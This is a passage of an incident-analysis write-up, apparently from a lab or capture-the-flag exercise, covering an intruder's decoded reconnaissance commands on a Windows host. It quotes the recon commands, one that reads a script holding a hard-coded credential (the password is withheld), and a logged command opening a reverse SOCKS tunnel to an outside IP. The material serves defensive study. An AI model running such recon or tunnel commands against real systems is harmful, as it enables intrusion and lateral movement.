# Stage 4 - Internal reconnaissance

The commands in this stage were recovered by decoding the `q` parameter of the C2 requests. Each screenshot is a CyberChef From Base64 step over one captured value, so the commands below are what the operator actually sent, not a reconstruction.

## The commands, in the order they were decoded

| # | Decoded command | What came back |
| --- | --- | --- |
| 1 | `whoami` | `tempest\benimaru` |
| 2 | `pwd` | `C:\Windows\system32` |
| 3 | `dir C:\Users` | `benimaru`, `Public`, `rimuru` |
| 4 | `net users` | `Administrator`, `benimaru`, `DefaultAccount`, `Guest`, `rimuru`, `WDAGUtilityAccount` |
| 5 | `net localgroup administrators` | `Administrator`, `rimuru` |
| 6 | `dir C:\users\benimaru\Desktop` | `automation.ps1` (268 bytes), `Microsoft Edge.lnk` (1446 bytes) |
| 7 | `dir C:\Users\benimaru\documents` | no listing captured in this screenshot |
| 8 | `cat C:\Users\Benimaru\Desktop\automation.ps1` | the script body, including a credential |

Evidence: [command.1.png.png](../../Evidence/05-Internal-Reconnaissance/command.1.png.png), [command.2.png.png](../../Evidence/05-Internal-Reconnaissance/command.2.png.png), [encodded.command.3.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.3.png), [encodded.command.4.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.4.png), [encodded.command.5.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.5.png), [encodded.command.6.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.6.png), [encodded.command.7.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.7.png), [encodded.command.8.png](../../Evidence/05-Internal-Reconnaissance/encodded.command.8.png)

## What the operator was after

The first two commands are orientation: who am I, where am I. `dir C:\Users` and `net users` answer a different question, which is who else is on this machine. The answer includes a second real account, `rimuru`, and the next command asks which accounts are administrators. `rimuru` is one of them; `benimaru`, the account the intrusion started from, is not.

So the reconnaissance was not looking for files. It was looking for a route from the user account it had to an account with more authority on the same host, and it found one.

The desktop listing then picked out a single interesting file by name and size, and the last command reads it. The script builds a PowerShell `PSCredential` from a username and a hard-coded password stored in plaintext in the file, which is exactly what an operator looking to move to another account would want to read. The password itself is not reproduced in this write-up.

## The tunnel opens at the same time

Sysmon Event ID 1 at `2022-06-20 17:18:48.723`, filtered on `ch.exe`, gives:

```
"C:\Users\benimaru\Downloads\ch.exe" client 167.71.199.191:8080 R:socks
```

The process has no company, description or original filename recorded, so it is unsigned or stripped. The arguments ask for a reverse SOCKS proxy back to the delivery host, which turns the infected host into an entry point for anything the operator wants to reach inside the network without sending a new tool to the machine.

Evidence: [reverse.socks .7.png](../../Evidence/05-Internal-Reconnaissance/reverse.socks%20.7.png)

## What this does not show

- The command list is only as complete as the captured values. Commands whose output was never decoded into a screenshot are not in this repository.
- No successful use of the credential found in `automation.ps1`. Reading it and using it are different events, and only the first is in evidence here.
- Command 7 returned nothing usable in the screenshot, so whether `Documents` held anything is not recorded.
